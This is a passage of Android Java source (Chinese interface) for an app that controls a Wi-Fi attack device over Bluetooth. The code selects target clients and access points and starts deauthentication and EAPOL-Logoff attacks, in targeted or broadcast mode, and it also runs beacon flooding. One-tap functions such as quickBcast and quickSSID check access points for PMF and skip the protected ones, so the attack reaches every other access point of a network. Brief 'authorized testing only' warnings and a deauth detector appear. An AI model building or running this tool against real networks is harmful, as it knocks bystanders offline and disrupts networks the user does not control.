        sentLp.topMargin = dp(2);
        hero.addView(tvSent, sentLp);
        tvPpsSub = text("平均 — · 峰值 —", 12, cDim, false);
        LinearLayout.LayoutParams subLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        subLp.topMargin = dp(2);
        hero.addView(tvPpsSub, subLp);

        LinearLayout ageRow = row();
        tvAge = text("等待数据…", 11, cDim, false);
        ageRow.addView(tvAge, weight());
        Button refreshBtn = button("刷新", 0);
        refreshBtn.setMinHeight(dp(34));
        refreshBtn.setMinWidth(dp(64));
        refreshBtn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        refreshBtn.setOnClickListener(v -> { toast("正在刷新状态"); refresh(); });
        ageRow.addView(refreshBtn);
        hero.addView(ageRow);

        spark = new Sparkline(this);
        LinearLayout.LayoutParams sparkLp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(84));
        sparkLp.topMargin = dp(8);
        hero.addView(spark, sparkLp);
        col.addView(hero);

        LinearLayout m = card();
        section(m, "运行指标");
        LinearLayout g1 = row();
        g1.addView(metricBox("温度", tvTemp = text("—", 19, cTxt, true)));
        g1.addView(metricBox("运行", tvUp = text("—", 19, cTxt, true)));
        m.addView(g1);
        LinearLayout g2 = row();
        g2.addView(metricBox("空闲堆", tvHeap = text("—", 19, cTxt, true)));
        g2.addView(metricBox("热点客户端", tvClients = text("—", 19, cTxt, true)));
        m.addView(g2);
        col.addView(m);

        LinearLayout sess = card();
        section(sess, "本次会话");
        tvSession = mono("尚未开始", 12, cDim);
        sess.addView(tvSession);
        col.addView(sess);

        LinearLayout t = card();
        section(t, "目标客户端");
        etTarget = input("aa:bb:cc:dd:ee:ff", InputType.TYPE_CLASS_TEXT);
        Button setTarget = button("设置", 1);
        setTarget.setOnClickListener(v -> {
            String s = etTarget.getText().toString().trim();
            if (s.isEmpty()) { toast("请输入 MAC"); return; }
            prefs.edit().putString("target", s).apply();
            cmd("target " + s, "目标已设置", () -> {
                target = s;
                targetSet = true;
                render();
            });
        });
        addRow(t, etTarget, setTarget);
        LinearLayout r2 = row();
        Button find = button("定位", 0);
        find.setOnClickListener(v -> doFindsta());
        btnWatch = button("监控", 0);
        btnWatch.setOnClickListener(v -> toggleWatch());
        r2.addView(find, weight());
        View gap = new View(this);
        r2.addView(gap, new LinearLayout.LayoutParams(dp(8), 1));
        r2.addView(btnWatch, weight());
        View gapT = new View(this);
        r2.addView(gapT, new LinearLayout.LayoutParams(dp(8), 1));
        Button clearT = button("清除", 0);
        clearT.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        clearT.setMinHeight(dp(40));
        clearT.setMinWidth(dp(60));
        clearT.setOnClickListener(v -> cmd("target clear", "目标已清除", () -> {
            target = "";
            targetSet = false;
            etTarget.setText("");
            prefs.edit().remove("target").apply();
            render();
        }));
        r2.addView(clearT);
        t.addView(r2);
        tvWatch = text("未监控", 11.5f, cDim, false);
        tvWatch.setPadding(0, dp(8), 0, 0);
        t.addView(tvWatch);
        col.addView(t);

        LinearLayout bss = card();
        section(bss, "攻击 BSSID");
        bssidBox = new LinearLayout(this);
        bssidBox.setOrientation(LinearLayout.VERTICAL);
        bss.addView(bssidBox);
        tvBssidEmpty = text("还没有添加，去「扫描」页点 AP 添加", 12, cDim, false);
        tvBssidEmpty.setPadding(0, dp(8), 0, 0);
        bssidBox.addView(tvBssidEmpty);
        Button clearAll = button("清空 BSSID 列表", 0);
        clearAll.setOnClickListener(v -> cmd("clear", "已清空", () -> {
            bssids.clear();
            bssidSig = "";
            render();
        }));
        addRow(bss, clearAll);
        col.addView(bss);

        LinearLayout atk = card();
        section(atk, "攻击");
        bcastSwitch = new Switch(this);
        bcastSwitch.setText("广播模式（对整台 AP，无需目标）");
        bcastSwitch.setTextColor(cTxt);
        bcastSwitch.setChecked(bcast);
        bcastSwitch.setOnCheckedChangeListener((v, checked) ->
                cmd("bcast " + (checked ? "on" : "off"),
                        checked ? "广播模式已开启" : "广播模式已关闭"));
        atk.addView(bcastSwitch);
        mixSwitch = new Switch(this);
        mixSwitch.setText("定向 + 广播同发（更可靠）");
        mixSwitch.setTextColor(cTxt);
        mixSwitch.setChecked(mix);
        mixSwitch.setOnCheckedChangeListener((v, checked) ->
                cmd("mix " + (checked ? "on" : "off"),
                        checked ? "定向+广播同发" : "仅发送单一模式"));
        atk.addView(mixSwitch);
        allStaSwitch = new Switch(this);
        allStaSwitch.setText("对全部客户端定向（先做客户端发现）");
        allStaSwitch.setTextColor(cTxt);
        allStaSwitch.setChecked(allSta);
        allStaSwitch.setOnCheckedChangeListener((v, checked) ->
                cmd("allsta " + (checked ? "on" : "off"),
                        checked ? "将定向每个已发现客户端" : "仅按广播/单目标发送"));
        atk.addView(allStaSwitch);
        LinearLayout r3 = row();
        btnMode = button("Deauth", 0);
        btnMode.setOnClickListener(v -> {
            String next = "deauth".equals(mode) ? "eapol" : "deauth";
            cmd("mode " + next, "已切换为 "
                    + ("eapol".equals(next) ? "EAPOL-Logoff 模式" : "Deauth 断开模式"));
        });
        etDuration = input("自动停止秒数(可空)", InputType.TYPE_CLASS_NUMBER);
        r3.addView(btnMode, weight());
        View gap2 = new View(this);
        r3.addView(gap2, new LinearLayout.LayoutParams(dp(8), 1));
        r3.addView(etDuration, weight());
        atk.addView(r3);
        tvAtkHint = text("", 11, cWarn, false);
        tvAtkHint.setPadding(0, dp(8), 0, 0);
        atk.addView(tvAtkHint);
        col.addView(atk);
        return col;
    }

    private View buildScan() {
        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setPadding(0, 0, 0, dp(8));

        LinearLayout phone = card();
        section(phone, "手机扫描（先扫后发）");
        Button pb = button("用手机扫描 Wi-Fi", 1);
        pb.setOnClickListener(v -> phoneScan());
        addRow(phone, pb);
        TextView ph = text("手机扫到后点条目，发给设备验证，通过才加入攻击列表", 11, cDim, false);
        ph.setPadding(0, dp(6), 0, 0);
        phone.addView(ph);
        phoneList = new LinearLayout(this);
        phoneList.setOrientation(LinearLayout.VERTICAL);
        phone.addView(phoneList);
        col.addView(phone);

        LinearLayout cli = card();
        section(cli, "客户端发现");
        LinearLayout strow = row();
        Button st = button("全信道发现", 1);
        st.setOnClickListener(v -> doStations(0));
        Button stCh = button("仅 ch" + curCh, 0);
        btnStaCh = stCh;
        stCh.setOnClickListener(v -> doStations(curCh));
        strow.addView(st, weight());
        View stg = new View(this);
        strow.addView(stg, new LinearLayout.LayoutParams(dp(8), 1));
        strow.addView(stCh, weight());
        cli.addView(strow);
        LinearLayout sr = row();
        Button sClear = button("清空结果", 0);
        sClear.setOnClickListener(v -> {
            stas.clear();
            renderStations();
            toast("已清空本地结果");
        });
        sr.addView(sClear, weight());
        cli.addView(sr);
        TextView sh = text("被动监听各信道，收集在线客户端；点条目可直接设为目标", 11, cDim, false);
        sh.setPadding(0, dp(6), 0, 0);
        cli.addView(sh);
        staList = new LinearLayout(this);
        staList.setOrientation(LinearLayout.VERTICAL);
        cli.addView(staList);
        col.addView(cli);

        LinearLayout c = card();
        section(c, "扫描 WiFi");
        LinearLayout r = row();
        Button b1 = button("本信道", 0);
        b1.setOnClickListener(v -> doScan(false));
        Button b2 = button("全信道扫描", 1);
        b2.setOnClickListener(v -> doScan(true));
        r.addView(b1, weight());
        View gap = new View(this);
        r.addView(gap, new LinearLayout.LayoutParams(dp(8), 1));
        r.addView(b2, weight());
        c.addView(r);
        scanProgress = new ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal);
        scanProgress.setMax(100);
        scanProgress.setVisibility(View.GONE);
        try {
            scanProgress.getProgressDrawable().setTint(cAccent);
        } catch (Throwable ignored) {}
        LinearLayout.LayoutParams plp2 = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(6));
        plp2.topMargin = dp(10);
        c.addView(scanProgress, plp2);
        scanProgressText = text("", 10.5f, cDim, false);
        scanProgressText.setPadding(0, dp(4), 0, 0);
        scanProgressText.setVisibility(View.GONE);
        c.addView(scanProgressText);

        LinearLayout f = row();
        f.addView(chip("全部", 0));
        f.addView(chip("2.4G", 1));
        f.addView(chip("5G", 2));
        c.addView(f);
        tvScanSummary = mono("—", 10.5f, cDim);
        tvScanSummary.setPadding(0, dp(8), 0, 0);
        c.addView(tvScanSummary);
        btnChannel = button("信道 " + curCh, 0);
        btnChannel.setOnClickListener(v -> pickChannel());
        addRow(c, btnChannel);
        col.addView(c);

        apList = new LinearLayout(this);
        apList.setOrientation(LinearLayout.VERTICAL);
        col.addView(apList);
        styleChips();
        return col;
    }

    private View buildDiag() {
        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setPadding(0, 0, 0, dp(8));

        LinearLayout c = card();
        section(c, "设备信息");
        tvDiag = mono("—", 12, cTxt);
        tvDiag.setPadding(0, dp(8), 0, 0);
        c.addView(tvDiag);
        col.addView(c);

        LinearLayout p = card();
        section(p, "发射功率");
        txpBar = new SeekBar(this);
        txpBar.setMax(80);
        txpBar.setProgress(80);
        txpBar.setOnSeekBarChangeListener(new SeekBar.OnSeekBarChangeListener() {
            public void onProgressChanged(SeekBar s, int v, boolean u) {
                if (u) txpTxt = (v / 4) + " dBm";
            }
            public void onStartTrackingTouch(SeekBar s) {}
            public void onStopTrackingTouch(SeekBar s) {
                cmd("txp " + s.getProgress(), "功率已设置");
            }
        });
        p.addView(txpBar);
        p.addView(text("范围 0–20 dBm（默认 20）", 11, cDim, false));
        col.addView(p);

        LinearLayout g = card();
        section(g, "安全守护");
        guardSwitch = new Switch(this);
        guardSwitch.setText("断开蓝牙时自动停止攻击");
        guardSwitch.setTextColor(cTxt);
        guardSwitch.setChecked(true);
        guardSwitch.setOnCheckedChangeListener((v, checked) ->
                cmd("guard " + (checked ? "on" : "off"), checked ? "守护已开启" : "守护已关闭"));
        g.addView(guardSwitch);
        col.addView(g);

        LinearLayout d = card();
        section(d, "Deauth 检测（监听附近）");
        detectSwitch = new Switch(this);
        detectSwitch.setText("被动监听 deauth / disassoc 帧");
        detectSwitch.setTextColor(cTxt);
        detectSwitch.setOnCheckedChangeListener((v, checked) ->
                cmd("detect " + (checked ? "on" : "off"),
                        checked ? "检测已开启" : "检测已关闭"));
        d.addView(detectSwitch);
        tvDetect = mono("检测到 0 帧", 12, cDim);
        tvDetect.setPadding(0, dp(6), 0, 0);
        d.addView(tvDetect);
        col.addView(d);

        LinearLayout bc = card();
        section(bc, "Beacon 泛洪（实验）");
        tvBeacon = mono("未运行", 12, cDim);
        bc.addView(tvBeacon);
        LinearLayout b1 = row();
        etBeaconCh = input("信道", InputType.TYPE_CLASS_NUMBER);
        etBeaconCh.setText("36");
        etBeaconN = input("数量", InputType.TYPE_CLASS_NUMBER);
        etBeaconN.setText("8");
        b1.addView(etBeaconCh, weight());
        View bg1 = new View(this);
        b1.addView(bg1, new LinearLayout.LayoutParams(dp(8), 1));
        b1.addView(etBeaconN, weight());
        bc.addView(b1);
        etBeaconList = input("自定义 SSID（逗号分隔，留空用自动）", InputType.TYPE_CLASS_TEXT);
        bc.addView(etBeaconList);
        LinearLayout b2 = row();
        Button bStart = button("开始泛洪", 1);
        bStart.setOnClickListener(v -> confirmBeacon());
        Button bStop = button("停止", 2);
        bStop.setOnClickListener(v -> cmd("beacon stop", "已停止泛洪"));
        b2.addView(bStart, weight());
        View bg2 = new View(this);
        b2.addView(bg2, new LinearLayout.LayoutParams(dp(8), 1));
        b2.addView(bStop, weight());
        bc.addView(b2);
        TextView bwarn = text("仅限授权测试：干扰同信道设备，且占用 Wi-Fi 射频（不能同时扫描/攻击）",
                10.5f, cWarn, false);
        bwarn.setPadding(0, dp(8), 0, 0);
        bc.addView(bwarn);
        col.addView(bc);

        LinearLayout hp = card();
        section(hp, "设备热点（AP）");
        apSwitch = new Switch(this);
        apSwitch.setText("开启热点");
        apSwitch.setTextColor(cTxt);
        apSwitch.setOnCheckedChangeListener((v, checked) ->
                cmd("ap " + (checked ? "on" : "off"), checked ? "热点已开启" : "热点已关闭"));
        hp.addView(apSwitch);
        hp.addView(text("SSID c5-deauth · 密码 deauth1234", 10.5f, cDim, false));
        col.addView(hp);


        LinearLayout x = card();
        section(x, "维护");
        LinearLayout r = row();
        Button export = button("导出扫描结果", 0);
        export.setOnClickListener(v -> exportCsv());
        Button reboot = button("重启设备", 2);
        reboot.setOnClickListener(v -> confirmReboot());
        r.addView(export, weight());
        View gap = new View(this);
        r.addView(gap, new LinearLayout.LayoutParams(dp(8), 1));
        r.addView(reboot, weight());
        x.addView(r);
        LinearLayout rr = row();
        Button risk = button("风险提示与使用条款", 0);
        risk.setOnClickListener(v -> showRiskDialog(false));
        rr.addView(risk, weight());
        x.addView(rr);
        col.addView(x);
        return col;
    }

    private EditText etBeaconCh, etBeaconN, etBeaconList;

    private int parseInt(EditText e, int def) {
        try {
            return Integer.parseInt(e.getText().toString().trim());
        } catch (Exception ex) {
            return def;
        }
    }

    private void confirmBeacon() {
        if (running) { toast("请先停止攻击"); return; }
        final String list = etBeaconList == null ? "" : etBeaconList.getText().toString().trim();
        final int ch = parseInt(etBeaconCh, 36);
        final int n = Math.max(1, parseInt(etBeaconN, 8));
        final String line = list.isEmpty()
                ? "beacon start " + ch + " auto " + n
                : "beacon start " + ch + " " + list;
        new AlertDialog.Builder(this)
                .setTitle("确认开启 Beacon 泛洪")
                .setMessage("会占用 Wi-Fi 射频并干扰同信道设备，仅限你拥有或获授权的环境。继续？")
                .setPositiveButton("开始", (d, w) -> cmd(line, "泛洪已启动"))
                .setNegativeButton("取消", null)
                .show();
    }

    private View buildLog() {
        LinearLayout col = new LinearLayout(this);
        col.setOrientation(LinearLayout.VERTICAL);
        col.setPadding(0, 0, 0, dp(8));

        LinearLayout c = card();
        section(c, "日志");
        LinearLayout f = row();
        f.addView(logChip("全部", 0));
        f.addView(logChip("警告", 1));
        f.addView(logChip("错误", 2));
        c.addView(f);
        Button copy = button("复制全部", 0);
        copy.setOnClickListener(v -> copyLog());
        addRow(c, copy);
        col.addView(c);

        LinearLayout lc = card();
        tvLog = mono("", 11, cTxt);
        tvLog.setLineSpacing(dp(3), 1f);
        lc.addView(tvLog);
        col.addView(lc);
        styleLogChips();
        renderLog();
        return col;
    }

    private TextView chip(String label, int band) {
        TextView t = text(label, 12, cDim, true);
        t.setGravity(Gravity.CENTER);
        t.setPadding(dp(14), dp(7), dp(14), dp(7));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.rightMargin = dp(8);
        lp.topMargin = dp(9);
        t.setLayoutParams(lp);
        t.setTag(band);
        bandChips.add(t);
        t.setOnClickListener(v -> { bandFilter = band; renderAps(); });
        return t;
    }

    private final List<TextView> logChips = new ArrayList<>();

    private TextView logChip(String label, int level) {
        TextView t = text(label, 12, cDim, true);
        t.setGravity(Gravity.CENTER);
        t.setPadding(dp(14), dp(7), dp(14), dp(7));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        lp.rightMargin = dp(8);
        lp.topMargin = dp(9);
        t.setLayoutParams(lp);
        t.setTag(level);
        logChips.add(t);
        t.setOnClickListener(v -> { logFilter = level; styleLogChips(); renderLog(); });
        return t;
    }

    private void styleChips() {
        for (TextView t : bandChips) {
            boolean on = ((Integer) t.getTag()) == bandFilter;
            t.setTextColor(on ? (themeMode == 1 ? 0xFFFFFFFF : 0xFF052E2B) : cDim);
            t.setBackground(on ? round(cAccent, 10, 0) : round(cCardIn, 10, cLine));
        }
    }

    private void styleLogChips() {
        int[] colors = {cAccent, cWarn, cDanger};
        for (TextView t : logChips) {
            int lv = (Integer) t.getTag();
            boolean on = lv == logFilter;
            t.setTextColor(on ? (themeMode == 1 ? 0xFFFFFFFF : 0xFF052E2B) : cDim);
            t.setBackground(on ? round(colors[lv], 10, 0) : round(cCardIn, 10, cLine));
        }
    }

    // ================================================================ render

    private String sessionText() {
        if (sessionStart == 0) return "尚未开始";
        long end = running ? System.currentTimeMillis() : sessionEnd;
        long dur = Math.max(0, end - sessionStart) / 1000;
        long avg = ppsN > 0 ? ppsSum / ppsN : 0;
        return String.format(Locale.US,
                "时长 %02d:%02d   发送 %d   平均 %d pps   峰值 %d pps\n"
                + "目标 %s   BSSID %d 个   定向客户端 %d   失败 %d",
                dur / 60, dur % 60, sent - sessionBase, avg, ppsPeak,
                target.isEmpty() ? "未设置" : target, bssids.size(), matchedClients,
                txFail - failBase);
    }

    private void render() {
        tvState.setText(running ? "运行中" : "停止");
        tvState.setTextColor(running ? cDanger : cTxt);
        tvMode.setText("eapol".equals(mode) ? "EAPOL" : "Deauth");
        tvPps.setText((running ? Math.round(ppsEma) : 0) + " pps");
        tvSent.setText("已发送 " + sent + "  失败 " + txFail);
        if (tvPpsSub != null) {
            long avg = ppsN > 0 ? ppsSum / ppsN : 0;
            tvPpsSub.setText("平均 " + avg + "  ·  峰值 " + ppsPeak);
        }
        tvTemp.setText(tempTxt);
        if (tvTemp != null) {
            tvTemp.setTextColor(Double.isNaN(tempC) ? cTxt
                    : tempC >= 75 ? cDanger : tempC >= 60 ? cWarn : cTxt);
        }
        tvUp.setText(upTxt);
        tvHeap.setText(heapTxt);
        tvClients.setText(cliTxt);
        if (tvSession != null) tvSession.setText(sessionText());
        if (tvBeacon != null) {
            tvBeacon.setText(beaconOn
                    ? "运行中 · " + beaconSsids + " 个 SSID · ch" + beaconCh
                      + " · 已发 " + beaconTotal
                    : "未运行");
            tvBeacon.setTextColor(beaconOn ? cWarn : cDim);
        }
        if (apSwitch != null && apSwitch.isChecked() != apOn) {
            apSwitch.setOnCheckedChangeListener(null);
            apSwitch.setChecked(apOn);
            apSwitch.setOnCheckedChangeListener((v, checked) ->
                    cmd("ap " + (checked ? "on" : "off"),
                            checked ? "热点已开启" : "热点已关闭"));
        }
        if (btnMode != null) btnMode.setText("模式：" + ("eapol".equals(mode) ? "EAPOL-Logoff" : "Deauth"));
        if (btnChannel != null) btnChannel.setText("信道 " + curCh);
        if (btnStaCh != null) btnStaCh.setText("仅 ch" + curCh);
        if (tvAge != null) {
            long age = lastStateAt == 0 ? -1 : (System.currentTimeMillis() - lastStateAt) / 1000;
            tvAge.setText(age < 0 ? "等待数据…" : ("更新于 " + age + "s 前"));
            tvAge.setTextColor(age > 6 ? cWarn : cDim);
        }
        btnWatch.setText(watchOn ? "停止监控" : "监控");
        if (tvWatch != null) tvWatch.setText(watchTxt);
        if (tvDiag != null) {
            tvDiag.setText(String.format(Locale.US,
                    "版本    %s\n信道    %d\n功率    %s\n守护    %s\n监控    %s\n目标    %s",
                    verTxt, curCh, txpTxt, guardTxt, watchOn ? "开" : "关",
                    target.isEmpty() ? "未设置" : target));
        }
        if (!etTarget.hasFocus()) {
            String cur = etTarget.getText().toString();
            if (!target.isEmpty() && !cur.equals(target)) {
                etTarget.setText(target);
            } else if (target.isEmpty() && !cur.isEmpty()) {
                etTarget.setText("");
            }
        }
        StringBuilder sig = new StringBuilder();
        for (String[] b : bssids) {
            sig.append(b[0]).append('#').append(b[1]).append(';');
        }
        if (!sig.toString().equals(bssidSig)) {
            bssidSig = sig.toString();
            bssidBox.removeAllViews();
            if (bssids.isEmpty()) {
                bssidBox.addView(tvBssidEmpty);
            } else {
                for (int i = 0; i < bssids.size(); i++) {
                    final int idx = i;
                    String[] b = bssids.get(i);
                    LinearLayout row = new LinearLayout(this);
                    row.setOrientation(LinearLayout.HORIZONTAL);
                    row.setGravity(Gravity.CENTER_VERTICAL);
                    row.setPadding(0, dp(8), 0, dp(8));
                    LinearLayout left = new LinearLayout(this);
                    left.setOrientation(LinearLayout.VERTICAL);
                    String ssid = b.length > 2 ? b[2] : "";
                    if (!ssid.isEmpty()) {
                        TextView name = text(ssid, 13, cTxt, true);
                        name.setSingleLine(true);
                        name.setEllipsize(TextUtils.TruncateAt.END);
                        left.addView(name);
                    }
                    left.addView(mono(b[0] + "   ch" + b[1], 11, cDim));
                    row.addView(left, new LinearLayout.LayoutParams(0,
                            ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
                    TextView del = text("删除", 12, cDanger, true);
                    del.setPadding(dp(10), dp(4), dp(4), dp(4));
                    del.setOnClickListener(v -> cmd("del " + idx, "已删除"));
                    row.addView(del);
                    View divider = new View(this);
                    divider.setBackgroundColor(cLine);
                    LinearLayout wrap = new LinearLayout(this);
                    wrap.setOrientation(LinearLayout.VERTICAL);
                    wrap.addView(row);
                    wrap.addView(divider, new LinearLayout.LayoutParams(
                            ViewGroup.LayoutParams.MATCH_PARENT, 1));
                    bssidBox.addView(wrap);
                }
            }
        }
        refreshButtons();
    }

    private void renderAps() {
        if (apList == null) return;
        styleChips();
        apList.removeAllViews();

        if (tvScanSummary != null) {
            int n2 = 0, n5 = 0, best = -120;
            Map<Integer, Integer> chs = new HashMap<>();
            for (Ap a : aps) {
                if (a.ch <= 14) n2++; else n5++;
                if (a.rssi > best) best = a.rssi;
                chs.put(a.ch, chs.containsKey(a.ch) ? chs.get(a.ch) + 1 : 1);
            }
            List<Map.Entry<Integer, Integer>> cl = new ArrayList<>(chs.entrySet());
            Collections.sort(cl, (x, y) -> y.getValue() - x.getValue());
            StringBuilder top = new StringBuilder();
            for (int i = 0; i < cl.size() && i < 4; i++) {
                top.append("ch").append(cl.get(i).getKey())
                   .append("×").append(cl.get(i).getValue()).append("  ");
            }
            tvScanSummary.setText(aps.isEmpty() ? "—"
                    : aps.size() + " 个 AP · 2.4G " + n2 + " / 5G " + n5
                      + " · 最强 " + best + " dBm\n" + top);
        }

        Map<String, List<Ap>> groups = new LinkedHashMap<>();
        for (Ap a : aps) {
            if (bandFilter == 1 && a.ch > 14) continue;
            if (bandFilter == 2 && a.ch <= 14) continue;
            String key = a.ssid == null || a.ssid.isEmpty() ? "hidden:" + a.mac : a.ssid;
            groups.computeIfAbsent(key, k -> new ArrayList<>()).add(a);
        }
        List<List<Ap>> ordered = new ArrayList<>(groups.values());
        for (List<Ap> g : ordered) Collections.sort(g, (x, y) -> Integer.compare(y.rssi, x.rssi));
        Collections.sort(ordered, (x, y) -> Integer.compare(y.get(0).rssi, x.get(0).rssi));

        if (ordered.isEmpty()) {
            LinearLayout c = card();
            c.addView(text("没有结果，点上面按钮扫描", 12.5f, cDim, false));
            apList.addView(c);
            return;
        }
        for (List<Ap> group : ordered) {
            Ap best = group.get(0);
            String name = (best.ssid == null || best.ssid.isEmpty()) ? "(隐藏网络)" : best.ssid;
            LinearLayout head = card();
            LinearLayout top = row();
            TextView ssid = text(name, 15, cTxt, true);
            ssid.setSingleLine(true);
            ssid.setEllipsize(TextUtils.TruncateAt.END);
            top.addView(ssid, new LinearLayout.LayoutParams(0,
                    ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
            TextView cnt = text(group.size() + " 个 BSSID", 10.5f, cDim, false);
            top.addView(cnt);
            boolean rogue = false;
            if (group.size() > 1
                    && group.get(0).mac != null && group.get(0).mac.length() >= 8) {
                String oui = group.get(0).mac.substring(0, 8);
                for (Ap x : group) {
                    if (x.mac == null || x.mac.length() < 8) {
                        continue;
                    }
                    if (!x.mac.substring(0, 8).equalsIgnoreCase(oui)) {
                        rogue = true;
                        break;
                    }
                }
            }
            if (rogue) {
                top.addView(text("  ⚠疑似克隆", 10.5f, cDanger, false));
            }
            head.addView(top);

            if (group.size() > 1) {
                Button all = button("全部加入攻击 BSSID", 0);
                all.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
                all.setMinHeight(dp(38));
                all.setOnClickListener(v -> addGroup(group));
                head.addView(all);
            }
            for (Ap a : group) {
                LinearLayout r = row();
                LinearLayout left = new LinearLayout(this);
                left.setOrientation(LinearLayout.VERTICAL);
                left.addView(mono(a.mac, 11.5f, cTxt));
                left.addView(text("ch" + a.ch + " · " + a.auth + " · " + a.rssi + " dBm",
                        10.5f, rssiColor(a.rssi), false));
                r.addView(left, new LinearLayout.LayoutParams(0,
                        ViewGroup.LayoutParams.WRAP_CONTENT, 1f));
                Button add = button("+", 0);
                add.setMinHeight(dp(34));
                add.setMinWidth(dp(44));
                add.setTextSize(TypedValue.COMPLEX_UNIT_SP, 16);
                add.setOnClickListener(v -> addBssid(a.mac, a.ch, a.ssid, "已加入 " + a.mac));
                r.addView(add);
                head.addView(r);
                r.setOnClickListener(v -> apMenu(a));
            }
            apList.addView(head);
        }
    }

    private void addGroup(List<Ap> group) {
        toast("正在加入 " + group.size() + " 个 BSSID…");
        io.execute(() -> {
            int ok = 0;
            for (Ap a : group) {
                try {
                    String line = "bssid " + a.mac + " " + a.ch
                            + (a.ssid != null && !a.ssid.isEmpty() ? " " + a.ssid : "");
                    JSONObject r = req(line, 5000);
                    if (r != null && r.optBoolean("ok")) {
                        ok++;
                        final Ap added = a;
                        ui.post(() -> localAddBssid(added.mac, added.ch, added.ssid));
                    }
                    Thread.sleep(60);   // let the write queue drain
                } catch (Exception ignored) {}
            }
            final int n = ok;
            ui.post(() -> { render(); toast("已加入 " + n + " 个"); refresh(); });
        });
    }

    private int rssiColor(int rssi) {
        if (rssi >= -55) return cOk;
        if (rssi >= -70) return cWarn;
        return cDanger;
    }

    private void apMenu(Ap a) {
        String[] items = {"设为目标客户端", "加入攻击 BSSID", "检查 PMF/RSN", "复制 BSSID",
                "广播攻击此 AP（一键）", "攻击此 SSID 全部 BSSID（一键）"};
        new AlertDialog.Builder(this)
                .setTitle(a.ssid == null || a.ssid.isEmpty() ? a.mac : a.ssid)
                .setItems(items, (d, i) -> {
                    if (i == 0) {
                        etTarget.setText(a.mac);
                        prefs.edit().putString("target", a.mac).apply();
                        cmd("target " + a.mac, "目标已设置", () -> {
                            target = a.mac;
                            targetSet = true;
                            render();
                        });
                    } else if (i == 1) {
                        cmd("bssid " + a.mac + " " + a.ch, "已加入 BSSID");
                    } else if (i == 2) {
                        checkRsn(a);
                    } else if (i == 3) {
                        ClipboardManager cm = (ClipboardManager) getSystemService(Context.CLIPBOARD_SERVICE);
                        cm.setPrimaryClip(ClipData.newPlainText("bssid", a.mac));
                        toast("已复制 " + a.mac);
                    } else if (i == 4) {
                        quickBcast(a);
                    } else {
                        quickSSID(a);
                    }
                })
                .show();
    }

    /** One tap: all BSSIDs of this SSID, PMF checked, then broadcast attack. */
    private void quickSSID(Ap a) {
        final String ssid = a.ssid == null ? "" : a.ssid;
        List<Ap> group = new ArrayList<>();
        for (Ap x : aps) {
            if (ssid.equals(x.ssid == null ? "" : x.ssid)) {
                group.add(x);
            }
        }
        if (group.isEmpty()) {
            group.add(a);
        }
        toast("检查 " + group.size() + " 个 BSSID 的 PMF…");
        io.execute(() -> {
            List<Ap> usable = new ArrayList<>();
            int pmf = 0;
            for (Ap x : group) {
                try {
                    JSONObject r = req("rsn " + x.mac + " " + x.ch, 15000);
                    if (r.optBoolean("ok")
                            && (r.optInt("mfpc", 0) == 1 || r.optInt("mfpr", 0) == 1)) {
                        pmf++;
                        continue;
                    }
                } catch (Exception ignored) {}
                usable.add(x);
            }
            if (usable.isEmpty()) {
                ui.post(() -> toast("该 SSID 开启了 PMF，deauth 无效"));
                return;
            }
            int ok = 0;
            for (Ap x : usable) {
                try {
                    JSONObject r = req("bssid " + x.mac + " " + x.ch
                            + (x.ssid == null || x.ssid.isEmpty() ? "" : " " + x.ssid), 6000);
                    if (r.optBoolean("ok")) {
                        ok++;
                        final Ap y = x;
                        ui.post(() -> localAddBssid(y.mac, y.ch, y.ssid));
                    }
                    Thread.sleep(50);
                } catch (Exception ignored) {}
            }
            try {
                req("bcast on", 4000);
                JSONObject r = req("start", 8000);
                boolean started = r.optBoolean("ok");
                String err = r.optString("err", "启动失败");
                final int added = ok;
                final int skipped = pmf;
                ui.post(() -> {
                    if (started) {
                        bcast = true;
                        toast("已对 " + added + " 个 BSSID 启动"
                                + (skipped > 0 ? "（跳过 " + skipped + " 个 PMF）" : ""));
                    } else {
                        toast(err);
                    }
                    render();
                    refresh();
                });
            } catch (Exception e) {
                ui.post(() -> toast("启动失败：" + e.getMessage()));
            }
        });
    }

    /** Marauder-style one-tap: add this AP, switch to broadcast, start. */
    private void quickBcast(Ap a) {
        toast("正在准备广播攻击…");
        io.execute(() -> {
            try {
                req("bssid " + a.mac + " " + a.ch
                        + (a.ssid != null && !a.ssid.isEmpty() ? " " + a.ssid : ""), 6000);
                req("bcast on", 4000);
                JSONObject r = req("start", 8000);
                boolean ok = r.optBoolean("ok");
                String err = r.optString("err", "启动失败");
                ui.post(() -> {
                    if (ok) {
                        bcast = true;
                        toast("已开始广播攻击 " + a.mac);
                        log("广播攻击 → " + a.mac, cDanger);
                    } else {
                        toast(err);
                    }
                    refresh();
                });
            } catch (Exception e) {
                ui.post(() -> toast("失败：" + e.getMessage()));
            }
        });
    }

    private void checkRsn(Ap a) {
        if (running) { toast("请先停止攻击再检查 PMF"); return; }
        toast("正在读取 RSN/PMF…");
        io.execute(() -> {
            try {
                JSONObject r = req("rsn " + a.mac + " " + a.ch, 15000);
                ui.post(() -> {
                    if (r == null || !r.optBoolean("ok")) {
                        toast("没抓到 beacon，靠近一点再试");
                        return;
                    }
                    boolean pmf = r.optInt("pmf", 0) == 1;
                    String msg = "AKM: " + r.optString("akm", "?")
                            + "\nMFPC: " + r.optInt("mfpc", 0)
                            + "   MFPR: " + r.optInt("mfpr", 0)
                            + (pmf ? "\n\n⚠ 该 AP 启用了 PMF，deauth 会被忽略。"
                                   : "\n\n未启用 PMF，deauth 通常有效。");
